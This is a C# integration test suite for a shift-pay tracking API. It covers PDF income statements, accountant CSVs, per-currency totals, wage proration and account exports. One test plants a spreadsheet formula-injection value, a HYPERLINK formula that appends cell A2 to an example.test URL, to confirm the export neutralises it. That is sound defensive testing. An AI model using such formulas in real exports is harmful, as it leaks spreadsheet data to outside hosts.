using System.IO.Compression;
using System.Net.Http.Json;
using System.Text;
using System.Text.Json;

using Xunit;

namespace Shifter.Api.Tests;

/// <summary>The papers, fetched as a person would fetch them.</summary>
[Collection("api")]
public sealed class PapersOverHttpTests(Api api)
{
    private static string Day(int day) => $"2026-07-{day:00}";

    private static async Task SeedMonthAsync(HttpClient client)
    {
        var made = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = "Вечер",
            symbol = (string?)null,
            location_id = (int?)null,
            start_time = "18:00",
            end_time = "02:00",
            salary_period = "hour",
            salary_amount = 200m,
            break_minutes = 0,
        });

        made.EnsureSuccessStatusCode();

        var shift = (await made.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        foreach (var day in new[] { 3, 4, 10, 11 })
        {
            (await client.PutAsJsonAsync($"/shifter/v1/days/{Day(day)}", new
            {
                shifts = new[]
                {
                    new
                    {
                        shift_id = shift,
                        worked = true,
                        needs_cover = false,
                        actual_start = (string?)null,
                        actual_end = (string?)null,
                        break_minutes = (int?)null,
                        revenue = (decimal?)null,
                    },
                },
                sales = Array.Empty<object>(),
                tips = 600m,
                tips_cash = (decimal?)null,
                deductions = 0m,
                deduction_reason = (string?)null,
                note = "смена; с «гильеметами» и \"настоящей\" кавычкой",
            })).EnsureSuccessStatusCode();
        }
    }

    [Fact]
    public async Task The_income_statement_is_a_real_pdf_with_the_honesty_line()
    {
        var (client, _) = await api.SignInAsync("pdf");

        await SeedMonthAsync(client);

        var response = await client.GetAsync(
            $"/shifter/v1/papers/income.pdf?from={Day(1)}&to={Day(31)}");

        response.EnsureSuccessStatusCode();

        var bytes = await response.Content.ReadAsByteArrayAsync();

        Assert.Equal("application/pdf", response.Content.Headers.ContentType?.MediaType);
        Assert.True(bytes.Length > 1_000, "a statement should not be an empty shell");
        Assert.Equal("%PDF", Encoding.ASCII.GetString(bytes, 0, 4));
    }

    [Fact]
    public async Task An_empty_period_is_refused_rather_than_papered()
    {
        // A statement over nothing is not a modest document, it is a blank
        // one with a signature line — worse than an error.
        var (client, _) = await api.SignInAsync("pdfempty");

        var response = await client.GetAsync(
            "/shifter/v1/papers/income.pdf?from=2019-01-01&to=2019-01-31");

        Assert.Equal(System.Net.HttpStatusCode.BadRequest, response.StatusCode);
    }

    [Fact]
    public async Task The_accountant_csv_is_the_most_boring_spreadsheet_money_can_be_written_in()
    {
        var (client, _) = await api.SignInAsync("acc");

        await SeedMonthAsync(client);

        var csv = await client.GetStringAsync(
            $"/shifter/v1/papers/accountant.csv?from={Day(1)}&to={Day(31)}");

        var lines = csv.TrimStart('﻿').Trim().Split("\r\n");

        // The header follows the reader. It was Ukrainian for everybody, in an
        // app that asks which language you read.
        Assert.Equal("Месяц;Валюта;Дней;Часов;Начислено;Из них чаевые;Поступило", lines[0]);
        // Four eight-hour shifts at 200 plus four days of 600 in tips.
        Assert.Equal("2026-07;UAH;4;32;8800;2400;0", lines[1]);

        var ua = await client.GetStringAsync(
            $"/shifter/v1/papers/accountant.csv?from={Day(1)}&to={Day(31)}&lang=uk");

        Assert.StartsWith(
            "Місяць;Валюта;Днів;Годин;Нараховано;З них чайові;Надійшло", ua.TrimStart('﻿'));
    }

    private static async Task ReceivedAsync(HttpClient client, decimal amount, string receivedOn)
        => (await client.PostAsJsonAsync("/shifter/v1/payouts", new
        {
            period_from = Day(1),
            period_to = Day(31),
            amount,
            received_on = receivedOn,
            note = (string?)null,
            location_id = (int?)null,
        })).EnsureSuccessStatusCode();

    [Fact]
    public async Task Money_that_arrives_in_a_month_with_no_work_is_on_the_papers()
    {
        var (client, _) = await api.SignInAsync("paidlater");

        await SeedMonthAsync(client);

        // July's work, paid mostly in July and the rest in August, when
        // nothing was worked any more.
        await ReceivedAsync(client, 8_000m, Day(31));
        await ReceivedAsync(client, 800m, "2026-08-05");

        var both = await SheetAsync(client, Day(1), "2026-08-31");

        Assert.Equal(["2026-07;UAH;4;32;8800;2400;8000", "2026-08;UAH;0;0;0;0;800"], both);

        // Everything received in the range, whatever month it came in.
        Assert.Equal(8_800m, both.Sum(line => decimal.Parse(
            line.Split(';')[^1], System.Globalization.CultureInfo.GetCultureInfo("ru-RU"))));

        Assert.Equal(["2026-08;UAH;0;0;0;0;800"], await SheetAsync(client, "2026-08-01", "2026-08-31"));

        // A statement over a month of money and no work is still a statement.
        var response = await client.GetAsync("/shifter/v1/papers/income.pdf?from=2026-08-01&to=2026-08-31");

        response.EnsureSuccessStatusCode();

        using var document = UglyToad.PdfPig.PdfDocument.Open(await response.Content.ReadAsByteArrayAsync());

        var text = string.Join(' ', document.GetPages().SelectMany(page => page.GetWords()).Select(word => word.Text))
            .Replace('\u00A0', ' ')
            .Replace('\u202F', ' ');

        Assert.Contains("800,00", text);
        Assert.Contains("Итого поступило", text);
    }

    /// <summary>A place paid in its own currency.</summary>
    private static async Task<int> PlaceInAsync(HttpClient client, string currency)
    {
        var place = await client.PostAsJsonAsync("/shifter/v1/locations", new
        {
            name = $"В {currency}",
            colour = "#1F3A5F",
            pay_period = "monthly",
            pay_day = 1,
            overtime_weekly_hours = 40d,
            overtime_multiplier = 1.5m,
            night_multiplier = 1m,
            night_from = "22:00",
            night_to = "06:00",
            public_holiday_multiplier = 1m,
            holiday_country = "",
            currency,
        });

        place.EnsureSuccessStatusCode();

        return (await place.Content.ReadFromJsonAsync<JsonElement>()).GetProperty("id").GetInt32();
    }

    /// <summary>An hourly shift at a place, at the hours given.</summary>
    private static async Task<int> HourlyAtAsync(HttpClient client, int place, decimal hourly, string start, string end)
    {
        var shift = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = $"{place} {start}",
            location_id = place,
            start_time = start,
            end_time = end,
            salary_period = "hour",
            salary_amount = hourly,
            break_minutes = 0,
        });

        shift.EnsureSuccessStatusCode();

        return (await shift.Content.ReadFromJsonAsync<JsonElement>()).GetProperty("id").GetInt32();
    }

    private static async Task WorkAsync(HttpClient client, string date, decimal? tips, params int[] shifts)
        => (await client.PutAsJsonAsync($"/shifter/v1/days/{date}", new
        {
            shifts = shifts.Select(shift => new { shift_id = shift, worked = true, needs_cover = false }),
            sales = Array.Empty<object>(),
            tips,
            deductions = 0m,
        })).EnsureSuccessStatusCode();

    [Fact]
    public async Task Money_in_two_currencies_is_written_down_currency_by_currency_and_never_added_up()
    {
        var (client, _) = await api.SignInAsync("twomoneys");

        // Almaty in tenge, Kraków in złoty: 2 000 ₸ and 30 zł an hour.
        var tenge = await PlaceInAsync(client, "KZT");
        var zloty = await PlaceInAsync(client, "PLN");

        var almaty = await HourlyAtAsync(client, tenge, 2_000m, "09:00", "17:00");
        var morning = await HourlyAtAsync(client, tenge, 2_000m, "09:00", "13:00");
        var krakow = await HourlyAtAsync(client, zloty, 30m, "10:00", "18:00");
        var evening = await HourlyAtAsync(client, zloty, 30m, "18:00", "22:00");

        await WorkAsync(client, "2026-11-03", null, almaty);
        await WorkAsync(client, "2026-11-04", null, krakow);

        // A day of both, with 50 in tips: they go whole to Kraków, the shift
        // that ended last, and none of them becomes tenge.
        await WorkAsync(client, "2026-11-05", 50m, morning, evening);

        foreach (var (place, amount, on) in new[] { (tenge, 16_000m, "2026-11-25"), (zloty, 240m, "2026-11-20") })
        {
            (await client.PostAsJsonAsync("/shifter/v1/payouts", new
            {
                period_from = "2026-11-01",
                period_to = "2026-11-30",
                amount,
                received_on = on,
                location_id = place,
            })).EnsureSuccessStatusCode();
        }

        Assert.Equal(
            ["2026-11;KZT;2;12;24000;0;16000", "2026-11;PLN;2;12;410;50;240"],
            await SheetAsync(client, "2026-11-01", "2026-11-30"));

        var response = await client.GetAsync("/shifter/v1/papers/income.pdf?from=2026-11-01&to=2026-11-30");

        response.EnsureSuccessStatusCode();

        using var document = UglyToad.PdfPig.PdfDocument.Open(await response.Content.ReadAsByteArrayAsync());

        var text = System.Text.RegularExpressions.Regex.Replace(
            string.Join(' ', document.GetPages().SelectMany(page => page.GetWords()).Select(word => word.Text))
                .Replace('\u00A0', ' ')
                .Replace('\u202F', ' '),
            @"\s+",
            " ");

        Assert.Contains("24 000,00 KZT", text);
        Assert.Contains("410,00 PLN", text);
        Assert.Contains("Итого начислено: 24 000,00 KZT", text);
        Assert.Contains("Итого начислено: 410,00 PLN", text);
        Assert.Contains("Итого поступило: 16 000,00 KZT", text);
        Assert.Contains("Итого поступило: 240,00 PLN", text);
        Assert.Contains("за вычетом отчислений с чаевых и удержаний, до удержания налога", text);
        Assert.Contains("не складываются", text);

        // Nowhere is the tenge and the złoty one number.
        Assert.DoesNotContain("24 410", text);
        Assert.DoesNotContain("16 240", text);
    }

    /// <summary>One monthly wage and the September days it was worked on.</summary>
    private static async Task WagedSeptemberAsync(HttpClient client, decimal wage, params int[] worked)
    {
        var made = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = "Оклад",
            symbol = (string?)null,
            location_id = (int?)null,
            start_time = "09:00",
            end_time = "17:00",
            salary_period = "month",
            salary_amount = wage,
            break_minutes = 0,
        });

        made.EnsureSuccessStatusCode();

        var shift = (await made.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        foreach (var day in worked)
        {
            (await client.PutAsJsonAsync($"/shifter/v1/days/2026-09-{day:00}", new
            {
                shifts = new[]
                {
                    new
                    {
                        shift_id = shift,
                        worked = true,
                        needs_cover = false,
                        actual_start = (string?)null,
                        actual_end = (string?)null,
                        break_minutes = (int?)null,
                        revenue = (decimal?)null,
                    },
                },
                sales = Array.Empty<object>(),
                tips = (decimal?)null,
                tips_cash = (decimal?)null,
                deductions = 0m,
                deduction_reason = (string?)null,
                note = (string?)null,
            })).EnsureSuccessStatusCode();
        }
    }

    /// <summary>The accountant's rows for a range, without the header.</summary>
    private static async Task<string[]> SheetAsync(HttpClient client, string from, string to)
        => (await client.GetStringAsync($"/shifter/v1/papers/accountant.csv?from={from}&to={to}"))
            .TrimStart('\uFEFF').Trim().Split("\r\n")[1..];

    /// <summary>What the calendar says the wage came to over the same days.</summary>
    private static async Task<decimal> CalendarWageAsync(HttpClient client, string from, string to)
        => JsonDocument.Parse(await client.GetStringAsync($"/shifter/v1/days?from={from}&to={to}"))
            .RootElement.GetProperty("period_earned").GetDecimal();

    [Fact]
    public async Task A_statement_over_a_whole_month_carries_the_whole_wage()
    {
        // The case that was always right, held where it is: a range that opens
        // on the first and closes on the last day sees every day the wage is
        // shared between.
        var (client, _) = await api.SignInAsync("wagewhole");

        await WagedSeptemberAsync(client, 30_000m, 1, 2, 3, 4, 14, 15, 21, 22);

        Assert.Equal(["2026-09;UAH;8;64;30000;0;0"], await SheetAsync(client, "2026-09-01", "2026-09-30"));
    }

    [Fact]
    public async Task A_statement_that_opens_or_closes_inside_a_month_takes_only_its_own_days_share_of_the_wage()
    {
        // Eight days worked in September on a monthly wage, so each is worth
        // an eighth of it wherever the statement happens to begin. The days
        // the wage is shared between were only read a week past either end of
        // the range: a statement from the 11th could not see the first two
        // days of the month, gave its four days two thirds of the wage, and
        // two statements that split September between them came to 40 000.
        var (client, _) = await api.SignInAsync("wagepart");

        await WagedSeptemberAsync(client, 30_000m, 1, 2, 3, 4, 14, 15, 21, 22);

        Assert.Equal(["2026-09;UAH;4;32;15000;0;0"], await SheetAsync(client, "2026-09-01", "2026-09-10"));
        Assert.Equal(["2026-09;UAH;4;32;15000;0;0"], await SheetAsync(client, "2026-09-11", "2026-09-30"));

        // The calendar has always said so, and the two have to agree: it is
        // the same money for the same days.
        Assert.Equal(15_000m, await CalendarWageAsync(client, "2026-09-01", "2026-09-10"));
        Assert.Equal(15_000m, await CalendarWageAsync(client, "2026-09-11", "2026-09-30"));
    }

    [Fact]
    public async Task A_statement_running_over_several_months_gives_the_first_one_its_share_and_no_more()
    {
        // «The last three months» opens wherever today minus ninety-one days
        // lands, which is the middle of a month more often than not.
        var (client, _) = await api.SignInAsync("wagespan");

        await WagedSeptemberAsync(client, 30_000m, 1, 2, 3, 4, 14, 15, 21, 22);

        Assert.Equal(["2026-09;UAH;2;16;7500;0;0"], await SheetAsync(client, "2026-09-20", "2026-11-30"));
        Assert.Equal(7_500m, await CalendarWageAsync(client, "2026-09-20", "2026-11-30"));
    }

    [Fact]
    public async Task The_takeout_holds_a_whole_account_and_only_that_account()
    {
        var (mine, _) = await api.SignInAsync("takeout");
        var (theirs, _) = await api.SignInAsync("bystander");

        await SeedMonthAsync(mine);

        // The bystander's day, which must not travel in my archive.
        var alien = await theirs.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = "ЧУЖАЯ СМЕНА",
            symbol = (string?)null,
            location_id = (int?)null,
            start_time = "10:00",
            end_time = "18:00",
            salary_period = "hour",
            salary_amount = 999m,
            break_minutes = 0,
        });

        alien.EnsureSuccessStatusCode();

        var response = await mine.GetAsync("/shifter/v1/account/export");

        response.EnsureSuccessStatusCode();

        using var zip = new ZipArchive(
            new MemoryStream(await response.Content.ReadAsByteArrayAsync()),
            ZipArchiveMode.Read);

        var names = zip.Entries.Select(entry => entry.FullName).ToArray();

        Assert.Contains("days.json", names);
        Assert.Contains("days.csv", names);
        Assert.Contains("shifts.json", names);
        Assert.Contains("README.txt", names);

        string ReadEntry(string name)
        {
            using var reader = new StreamReader(zip.GetEntry(name)!.Open());

            return reader.ReadToEnd();
        }

        var days = ReadEntry("days.json");

        Assert.Contains("Вечер", days);
        Assert.Contains("2026-07-03", days);

        // One person's life and nobody else's.
        foreach (var name in names.Where(entry => entry.EndsWith(".json")))
            Assert.DoesNotContain("ЧУЖАЯ", ReadEntry(name));

        // The CSV survives its own punctuation: the note carries a semicolon
        // (which forces the wrap) and an ASCII quote (which forces the
        // doubling), and a naive writer would have split the row on the first
        // and ended the cell on the second.
        var sheet = ReadEntry("days.csv");

        Assert.Contains("\"смена; с «гильеметами» и \"\"настоящей\"\" кавычкой\"", sheet);
    }

    /// <summary>A note that opens the way a formula does, with the separator and the quotes a real one carries.</summary>
    private const string FormulaLike = "=HYPERLINK(\"http://example.test/?\"&A2;\"открыть\")";

    /// <summary>One worked evening under a shift and a note of the caller's choosing.</summary>
    private static async Task WordedDayAsync(HttpClient client, string shiftName, string note)
    {
        var made = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = shiftName,
            symbol = (string?)null,
            location_id = (int?)null,
            start_time = "18:00",
            end_time = "02:00",
            salary_period = "hour",
            salary_amount = 200m,
            break_minutes = 0,
        });

        made.EnsureSuccessStatusCode();

        (await client.PutAsJsonAsync($"/shifter/v1/days/{Day(3)}", new
        {
            shifts = new[]
            {
                new
                {
                    shift_id = (await made.Content.ReadFromJsonAsync<JsonElement>()).GetProperty("id").GetInt32(),
                    worked = true,
                    needs_cover = false,
                    actual_start = (string?)null,
                    actual_end = (string?)null,
                    break_minutes = (int?)null,
                    revenue = (decimal?)null,
                },
            },
            sales = Array.Empty<object>(),
            tips = 600m,
            tips_cash = (decimal?)null,
            deductions = 0m,
            deduction_reason = (string?)null,
            note,
        })).EnsureSuccessStatusCode();
    }

    /// <summary>The archive's spreadsheet of days, as the file inside it.</summary>
    private static async Task<string> SheetOfDaysAsync(HttpClient client)
    {
        var response = await client.GetAsync("/shifter/v1/account/export");

        response.EnsureSuccessStatusCode();

        using var zip = new ZipArchive(
            new MemoryStream(await response.Content.ReadAsByteArrayAsync()),
            ZipArchiveMode.Read);

        using var reader = new StreamReader(zip.GetEntry("days.csv")!.Open());

        return await reader.ReadToEndAsync();
    }

    [Fact]
    public async Task The_takeouts_spreadsheet_marks_words_that_open_like_a_formula_as_text()
    {
        // A spreadsheet works out any cell that opens with =, +, - or @,
        // whoever typed it. The two columns of somebody's own words go out
        // with an apostrophe in front, which is how each of those programs is
        // told a cell is text; the figures between them are not touched.
        var (client, _) = await api.SignInAsync("sheetwords");

        await WordedDayAsync(client, "=Вечер", FormulaLike);

        var rows = (await SheetOfDaysAsync(client)).TrimStart('\uFEFF').Trim().Split("\r\n");

        Assert.Equal("Дата;Смена;Часы;Заработано;Чаевые;Валюта;Заметка", rows[0]);
        Assert.Equal(
            $"{Day(3)};'=Вечер;8;1600;600;UAH;\"'=HYPERLINK(\"\"http://example.test/?\"\"&A2;\"\"открыть\"\")\"",
            rows[1]);
    }

    [Fact]
    public async Task The_takeouts_spreadsheet_read_back_in_returns_the_note_as_it_was_written()
    {
        var (owner, _) = await api.SignInAsync("sheetout");

        await WordedDayAsync(owner, "=Вечер", FormulaLike);

        var sheet = await SheetOfDaysAsync(owner);

        // Carried into an empty account through the import door, which is what
        // the archive's own note says can be done with this file.
        var (fresh, _) = await api.SignInAsync("sheetin");

        MultipartFormDataContent Upload(params (string Name, string Value)[] fields)
        {
            var form = new MultipartFormDataContent();
            var file = new ByteArrayContent(Encoding.UTF8.GetBytes(sheet));

            file.Headers.ContentType = new System.Net.Http.Headers.MediaTypeHeaderValue("text/csv");
            form.Add(file, "file", "days.csv");

            foreach (var (name, value) in fields) form.Add(new StringContent(value), name);

            return form;
        }

        var looked = await fresh.PostAsync("/shifter/v1/import/csv/preview", Upload());

        looked.EnsureSuccessStatusCode();

        var preview = await looked.Content.ReadFromJsonAsync<JsonElement>();

        // What the person is shown before agreeing is the note itself, not
        // the note with the file's mark on it.
        Assert.Equal(FormulaLike, preview.GetProperty("rows")[0].GetProperty("note").GetString());

        // The columns as they were guessed, and the shift's name taken as the
        // place: the one column a person points at by hand.
        var mapping = preview.GetProperty("mapping").EnumerateObject()
            .ToDictionary(field => field.Name, field => field.Value.GetInt32());

        mapping["place"] = 1;

        var written = await fresh.PostAsync(
            "/shifter/v1/import/csv",
            Upload(("mapping", JsonSerializer.Serialize(mapping)), ("start", "18:00")));

        written.EnsureSuccessStatusCode();

        var day = JsonDocument.Parse(await fresh.GetStringAsync($"/shifter/v1/days?from={Day(3)}&to={Day(3)}"))
            .RootElement.GetProperty("days").EnumerateArray().Single();

        Assert.Equal(FormulaLike, day.GetProperty("note").GetString());
        Assert.Equal("=Вечер", day.GetProperty("shifts")[0].GetProperty("name").GetString());
    }

    [Fact]
    public async Task The_takeouts_spreadsheet_read_back_in_keeps_each_place_in_its_currency()
    {
        // A place in euros beside the app's own hryvnias. Read back without the
        // currency column the euros came back as hryvnias, the same figures in
        // the wrong money.
        var (owner, _) = await api.SignInAsync("sheeteur");

        var place = await owner.PostAsJsonAsync("/shifter/v1/locations", new
        {
            name = "Paris",
            address = (string?)null,
            colour = "#1F3A5F",
            pay_period = "monthly",
            pay_day = 10,
            pay_anchor = (DateOnly?)null,
            overtime_weekly_hours = 40d,
            overtime_multiplier = 1m,
            night_multiplier = 1m,
            night_from = "22:00",
            night_to = "06:00",
            public_holiday_multiplier = 1m,
            holiday_country = "",
            tip_out_of_tips_percent = 0m,
            tip_out_of_sales_percent = 0m,
            meal_deduction = 0m,
            tax_percent = 0m,
            tax_tips = false,
            holiday_percent = 0m,
            currency = "EUR",
        });

        place.EnsureSuccessStatusCode();

        async Task<int> ShiftAsync(string name, int? at, decimal rate)
        {
            var made = await owner.PostAsJsonAsync("/shifter/v1/shifts", new
            {
                name,
                symbol = (string?)null,
                location_id = at,
                start_time = "10:00",
                end_time = "18:00",
                salary_period = "hour",
                salary_amount = rate,
                break_minutes = 0,
            });

            made.EnsureSuccessStatusCode();

            return (await made.Content.ReadFromJsonAsync<JsonElement>()).GetProperty("id").GetInt32();
        }

        var euros = await ShiftAsync("Вечер", (await place.Content.ReadFromJsonAsync<JsonElement>()).GetProperty("id").GetInt32(), 20m);
        var hryvnias = await ShiftAsync("Дом", null, 200m);

        foreach (var (day, shift, tips) in new[] { (Day(3), euros, 50m), (Day(4), hryvnias, 100m) })
        {
            (await owner.PutAsJsonAsync($"/shifter/v1/days/{day}", new
            {
                shifts = new[]
                {
                    new
                    {
                        shift_id = shift,
                        worked = true,
                        needs_cover = false,
                        actual_start = (string?)null,
                        actual_end = (string?)null,
                        break_minutes = (int?)null,
                        revenue = (decimal?)null,
                    },
                },
                sales = Array.Empty<object>(),
                tips,
                tips_cash = (decimal?)null,
                deductions = 0m,
                deduction_reason = (string?)null,
                note = (string?)null,
            })).EnsureSuccessStatusCode();
        }

        var sheet = Encoding.UTF8.GetBytes(await SheetOfDaysAsync(owner));

        var (fresh, _) = await api.SignInAsync("sheeteurin");

        MultipartFormDataContent Upload(params (string Name, string Value)[] fields)
        {
            var form = new MultipartFormDataContent();

            form.Add(new ByteArrayContent(sheet), "file", "days.csv");

            foreach (var (name, value) in fields) form.Add(new StringContent(value), name);

            return form;
        }

        var preview = await (await fresh.PostAsync("/shifter/v1/import/csv/preview", Upload()))
            .Content.ReadFromJsonAsync<JsonElement>();

        (await fresh.PostAsync(
            "/shifter/v1/import/csv",
            Upload(("mapping", preview.GetProperty("mapping").GetRawText()), ("start", "10:00"))))
            .EnsureSuccessStatusCode();

        async Task<string[]> MoneyAsync(HttpClient client)
            => JsonDocument.Parse(await client.GetStringAsync($"/shifter/v1/days?from={Day(1)}&to={Day(31)}"))
                .RootElement.GetProperty("by_location").EnumerateArray()
                .Select(total =>
                {
                    var code = total.GetProperty("currency").GetString();

                    return $"{(string.IsNullOrEmpty(code) ? "UAH" : code)} {total.GetProperty("earned").GetDecimal():0.##} {total.GetProperty("tips").GetDecimal():0.##}";
                })
                .Order()
                .ToArray();

        Assert.Equal(["EUR 210", "UAH 1700"], (await MoneyAsync(owner)).Select(line => line[..line.LastIndexOf(' ')]));
        Assert.Equal(await MoneyAsync(owner), await MoneyAsync(fresh));
    }

    [Fact]
    public async Task The_chronicle_derives_the_chapters_and_keeps_the_note_private_shaped()
    {
        var (client, _) = await api.SignInAsync("chron");

        var place = await client.PostAsJsonAsync("/shifter/v1/locations", new
        {
            name = "Старый бар",
            address = (string?)null,
            colour = "#1F3A5F",
            pay_period = "monthly",
            pay_day = 10,
            pay_anchor = (DateOnly?)null,
            overtime_weekly_hours = 40d,
            overtime_multiplier = 1.5m,
            night_multiplier = 1m,
            night_from = "22:00",
            night_to = "06:00",
            public_holiday_multiplier = 1m,
            holiday_country = "",
            tip_out_of_tips_percent = 0m,
            tip_out_of_sales_percent = 0m,
            meal_deduction = 0m,
            tax_percent = 0m,
            tax_tips = false,
            holiday_percent = 0m,
            currency = (string?)null,
        });

        place.EnsureSuccessStatusCode();

        var placeId = (await place.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        var shift = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = "Смена",
            symbol = (string?)null,
            location_id = placeId,
            start_time = "10:00",
            end_time = "18:00",
            salary_period = "hour",
            salary_amount = 150m,
            break_minutes = 0,
        });

        shift.EnsureSuccessStatusCode();

        var shiftId = (await shift.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        foreach (var day in new[] { "2026-01-05", "2026-01-06" })
        {
            (await client.PutAsJsonAsync($"/shifter/v1/days/{day}", new
            {
                shifts = new[]
                {
                    new
                    {
                        shift_id = shiftId,
                        worked = true,
                        needs_cover = false,
                        actual_start = (string?)null,
                        actual_end = (string?)null,
                        break_minutes = (int?)null,
                        revenue = (decimal?)null,
                    },
                },
                sales = Array.Empty<object>(),
                tips = (decimal?)null,
                tips_cash = (decimal?)null,
                deductions = 0m,
                deduction_reason = (string?)null,
                note = (string?)null,
            })).EnsureSuccessStatusCode();
        }

        (await client.PutAsJsonAsync(
            $"/shifter/v1/papers/chronicle/{placeId}/note",
            new { note = "ушёл из-за штрафов" })).EnsureSuccessStatusCode();

        // A second place on a monthly wage: two worked days, salary 3000.
        // Its chapter must say 3000 — a per-day sum would say zero, which is
        // the exact lie the salary guard exists to catch.
        var salaried = await client.PostAsJsonAsync("/shifter/v1/locations", new
        {
            name = "Оклад",
            address = (string?)null,
            colour = "#254117",
            pay_period = "monthly",
            pay_day = 5,
            pay_anchor = (DateOnly?)null,
            overtime_weekly_hours = 60d,
            overtime_multiplier = 1.5m,
            night_multiplier = 1m,
            night_from = "22:00",
            night_to = "06:00",
            public_holiday_multiplier = 1m,
            holiday_country = "",
            tip_out_of_tips_percent = 0m,
            tip_out_of_sales_percent = 0m,
            meal_deduction = 0m,
            tax_percent = 0m,
            tax_tips = false,
            holiday_percent = 0m,
            currency = (string?)null,
        });

        salaried.EnsureSuccessStatusCode();

        var salariedId = (await salaried.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        var monthly = await client.PostAsJsonAsync("/shifter/v1/shifts", new
        {
            name = "Офис",
            symbol = (string?)null,
            location_id = salariedId,
            start_time = "09:00",
            end_time = "17:00",
            salary_period = "month",
            salary_amount = 3000m,
            break_minutes = 0,
        });

        monthly.EnsureSuccessStatusCode();

        var monthlyId = (await monthly.Content.ReadFromJsonAsync<JsonElement>())
            .GetProperty("id").GetInt32();

        foreach (var day in new[] { "2026-02-03", "2026-02-04" })
        {
            (await client.PutAsJsonAsync($"/shifter/v1/days/{day}", new
            {
                shifts = new[]
                {
                    new
                    {
                        shift_id = monthlyId,
                        worked = true,
                        needs_cover = false,
                        actual_start = (string?)null,
                        actual_end = (string?)null,
                        break_minutes = (int?)null,
                        revenue = (decimal?)null,
                    },
                },
                sales = Array.Empty<object>(),
                tips = (decimal?)null,
                tips_cash = (decimal?)null,
                deductions = 0m,
                deduction_reason = (string?)null,
                note = (string?)null,
            })).EnsureSuccessStatusCode();
        }

        var chapters = JsonDocument.Parse(await client.GetStringAsync(
            "/shifter/v1/papers/chronicle")).RootElement.EnumerateArray().ToArray();

        var salariedChapter = chapters.Single(one => one.GetProperty("location_id").GetInt32() == salariedId);

        Assert.Equal(3_000m, salariedChapter.GetProperty("earned").GetDecimal());

        var chapter = chapters.Single(one => one.GetProperty("location_id").GetInt32() == placeId);

        Assert.Equal("2026-01-05", chapter.GetProperty("first_day").GetString());
        Assert.Equal("2026-01-06", chapter.GetProperty("last_day").GetString());
        Assert.Equal(2, chapter.GetProperty("days").GetInt32());
        Assert.Equal(2_400m, chapter.GetProperty("earned").GetDecimal());
        Assert.Equal(150m, chapter.GetProperty("rate_first").GetDecimal());
        // Five weeks of silence is the record's own way of saying it ended.
        Assert.False(chapter.GetProperty("current").GetBoolean());
        Assert.Equal("ушёл из-за штрафов", chapter.GetProperty("note").GetString());
        // The chapter says whose money it counts: empty means the app's own.
        Assert.Equal("", chapter.GetProperty("currency").GetString());

        // And the reason it is private by construction: the CV endpoint must
        // never carry it. The note names the exact kind of sentence that must
        // not leak.
        var cv = await client.GetStringAsync("/shifter/v1/account/card");

        Assert.DoesNotContain("штраф", cv);
    }
}

